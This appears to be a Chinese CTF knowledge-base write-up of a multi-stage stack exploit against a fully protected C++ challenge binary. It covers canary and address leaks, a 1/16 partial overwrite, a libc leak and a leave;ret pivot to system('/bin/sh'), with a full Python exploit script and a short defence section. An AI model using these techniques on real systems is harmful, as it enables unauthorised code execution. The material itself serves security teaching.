---
id: ctf-pwn-allprotect-cpp-multi-stage-leak-leave-ret-stack-raise
title: 全保护 C++ 栈溢出多阶段：printf %s 越界读泄 canary/栈地址，2 字节部分覆盖返回地址重复位（1/16）抬栈，printf(read@got) 泄 libc，leave;ret 把栈迁到 buf 内 ROP 链执行 system
type: scenario
domain: ctf
path: ctf/pwn
technique: allprotect-cpp-multistage-leak-partial-overwrite-leave-ret-pivot
tags:
- pwn
- ctf
- stack
- x64
- pie
- full-relro
- canary
- partial-overwrite
- stack-pivot
- leave-ret
- libc-leak
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1302
  verified_at: '2026-12-15T11:43:50+08:00'
  notes: 已对照原文 pwn7 exp 与图04 核对：C++ read(0,&buf,0x28)+printf("????%s") / read 0x29+printf("6666%s") / read 0x40、name 逐字节 chr(ord^idx) 异或、a*0x19 覆 canary 低字节后 -0x61 还原、saved rbp -0x28 得 stack、b*0x18+p64(canary)、"c"*0x18+"a"*0x10+p64(canary)+"a"*8+"\xde\x50" 2 字节部分覆盖 1/16、piebase=leak-0x1440、pop_rdi_ret+0x14a3/leave_ret+0x10dc/vul+0x10de、pop rdi+read_got+printf_plt 泄 libc、leave;ret 迁移、/bin/sh+pop rdi+stack+system 均与原文一致。dedup 仅自身 exact 重复，其余 related 非同链，dedup_review 成立；无 sources 字段；无比赛名；domain=ctf=path 首段；无受影响版本；未复跑。
url: /docs/ctf/pwn/ctf-pwn-allprotect-cpp-multi-stage-leak-leave-ret-stack-raise/
draft: false
kb_aliases:
- 全保护 C++ 栈溢出
- printf %s 越界读泄 canary
- 2 字节部分覆盖返回地址 1/16
- leave ret 栈迁到 buf
- 多次 read 逐步泄漏 PIE libc
---

## 一句话结论

64 位 C++ 程序保护全开（PIE、Full RELRO、Canary、NX）且漏洞是同一函数里连续三次 `read` + `printf("%s")`：先用 `printf("????%s")` 越过缓冲区把 canary（把最低的 `\0` 覆成 'a' 后收到再减 0x61 还原）与栈地址读出来；第二次 `read 0x29` 只多 1 字节溢出、第三次 `read 0x40` 可利用的覆盖字节也太少，于是把返回地址的低 2 字节部分覆盖为同页内函数入口（1/16 爆破）重新进入该函数实现“抬栈”获得下一轮输入；第二轮用 `printf("%s")` 读到 PIE 地址（返回地址）算 PIE 基址，再用 `pop rdi; printf@plt` 打印 `read@got` 泄 libc，最后 `leave; ret` 把栈迁移到 buf 中预置的 ROP 链执行 `system("/bin/sh")`。

## 原理

- **保护**：64 位、PIE、Full RELRO、Canary、NX 全开（原文“保护全开”）；C++ 编写。
- **多阶段 read + printf %s 泄漏**：
  - `read(0, &buf, 0x28)` 后 `printf("????%s\n", &buf)`：读满 0x28（刚好写到 canary 前）后 `%s` 一直打印到 canary 的 `0x00` 字节，越界读到 canary 与后面的栈/返回地址；若先覆写 canary 最低字节（如 0x19 字节的 'a'）再打印，收回 8 字节后减 0x61 即还原 canary。
  - `read(0, &buf, 0x29)` 后 `printf("6666%s\n", &buf)`：只多 1 字节（off-by-one 入 canary 低字节）—— 仍需用正确 canary 覆盖回去。
  - `read(0, &buf, 0x40)`：能写到返回地址但只多出 2 字节（buf→canary 8 + saved rbp 8 → 返回地址只覆盖低 2 字节）。
- **0x29/0x40 的利用**：低 2 字节部分覆盖返回地址到同一页内的函数入口（地址低 12 位固定、高 4 位随机 → 1/16 概率），重新进入该函数（“把栈抬高/重入”），每轮都能再用 read/printf 泄漏；原文不需要迁到 bss。
- **泄漏 PIE**：重入后再次 read 0x29 + printf %s 读到返回地址（如 `piebase = leak - 0x1440`）。
- **泄漏 libc**：构造 `pop rdi; ret` + `read@got` + `printf@plt` 的 ROP，打印 read 的 libc 地址 → `libc.address = leak - libc.sym['read']`。
- **leave;ret 栈迁移**：第三次 read 的 payload 结构 = 0x28 字节 `gadget("a"*8 + pop_rdi + read_got + printf_plt)` + `p64(vul)` + `p64(canary)` + `p64(stack)` + `p64(leave_ret)`：函数返回时 `leave;ret` 把 rsp 设为先前泄漏的 buf 地址 `stack`，从 buf 里预置的 ROP 链继续（printf 泄 libc → 回到 vul 再发最终链）。
- **最终**：`/bin/sh\0 + pop rdi + stack + system`。

## 触发条件

- 64 位 C++ ELF，PIE + Canary + Full RELRO + NX 全开。
- 函数内多次 `read` + `printf("%s")`（无长度限制的 %s）形成越界读/小溢出。
- 输入名等前置检查可解（原文 name 逐字节 `chr(ord(c)^i)` 异或）。
- 返回地址只能部分覆盖（低 2 字节），需要 1/16 概率爆破并循环重试。

## 利用步骤

1. 处理前置输入：name 每个字符与下标异或（`admin` → `chr(ord(c)^i)` 编码）。
2. 第一阶段：`read 0x28` 时覆 canary 低字节（发送 `"a"*0x19`），`printf %s` 收到 0x18 个 'a' 后 8 字节 canary（−0x61 还原）与 6 字节 saved rbp（−0x28 得 buf 地址 `stack`）。
3. 第二阶段：`read 0x29` 回填正确 canary；`read 0x40` 发 `"c"*0x18 + "a"*0x10 + p64(canary) + "a"*8 + "\xde\x50"`（低 2 字节覆盖返回地址，1/16 命中回函数入口重入）。
4. 重入后再 read 0x29：`"b"*0x29`，printf 输出里 `piebase = leak - 0x1440`；算 `printf@plt/read@got/pop_rdi/leave_ret/vul`。
5. 第三次 read 0x40 发 `"a"*8 + pop_rdi + read_got + printf_plt + p64(vul) + p64(canary) + p64(stack) + p64(leave_ret)` → printf 泄 read 地址 → libc 基址。
6. 最终发 `/bin/sh\0 + pop_rdi + stack + system` 拿 shell；失败则 `while True` 重试（1/16）。

## PoC

```python
# 原文 exp 关键片段（PIE, Full RELRO, Canary, NX）
name = "admin"; new = "".join(chr(ord(name[i]) ^ i) for i in range(len(name)))
sl(new); ru("do you want to get something???\n")

sd("a"*0x19)
ru("a"*0x18)
canary = u64(p.recv(8)) - 0x61
stack  = u64(p.recv(6).ljust(8, "\x00")) - 0x28
ru("OK???\n"); sd("b"*0x18 + p64(canary))
ru("I think you can do something now\n")
sd("c"*0x18 + "a"*0x10 + p64(canary) + "a"*8 + "\xde\x50")   # 1/16 部分覆盖返回地址重入

# 重入后
sd("a"*0x21); ru("OK???\n"); sd("b"*0x29); ru("a"*8)
piebase = u64(p.recv(6).ljust(8, "\x00")) - 0x1440
pop_rdi_ret = piebase + 0x14a3; leave_ret = piebase + 0x10dc; vul = piebase + 0x10de

gadget = "a"*8 + p64(pop_rdi_ret) + p64(piebase + elf.got['read']) + p64(piebase + elf.plt['printf'])
pay = gadget + p64(vul) + p64(canary) + p64(stack) + p64(leave_ret)
sd(pay)
libc.address = u64(p.recv(6).ljust(8, "\x00")) - libc.sym["read"]

# 最终链
sd("a"*0x8); ru("OK???\n"); sd("b"*0x8); ru("I think you can do something now\n")
gadget = "/bin/sh\x00" + p64(pop_rdi_ret) + p64(stack) + p64(libc.sym["system"])
sd(gadget + p64(0) + p64(canary) + p64(stack-0x10) + p64(leave_ret))
getshell()
```

（地址/偏移为原文该题二进制值。）

## 变体与关联

- 同类：[[ctf-pwn-two-byte-overflow-saved-ebp-leave-ret-stack-pivot-backdoor]]（2 字节溢出改 saved ebp + leave_ret 栈迁移）、[[ctf-pwn-offbynull-stack-migration-format-leak-ret2libc]]（off-by-null 改 rbp 栈迁移 + 格式化串泄 libc）、[[ctf-pwn-format-canary-uaf-unsorted-ret2libc-all-protections]]（全保护多阶段泄漏）。
- 变体：无输出 %s 越界读时可用栈残留+盲爆破；部分覆盖可只喷 1 字节/2 字节按页内原位概率；栈迁移可用 `leave;ret` 或 `xchg rsp` gadget。
- 边界：PIE 下部分覆盖要 1/16 命中；canary 必须回填正确；Full RELRO 限制 GOT 覆写，只能走 ROP。

## 检测与防御

- 修复：`printf("%s")` 前保证 NUL 终止或用带长度的 `%.*s`；read 加 -1 留 NUL；开启栈保护与 PIE。
- 审计特征：同一函数多次 read 长度递增/紧贴 canary、无界 `%s` 打印栈、输入异或混淆。
- 观念：小溢出（1–2 字节）也可通过部分覆盖重入/迁移把一次泄漏变多次，直至拼接出完整利用链。
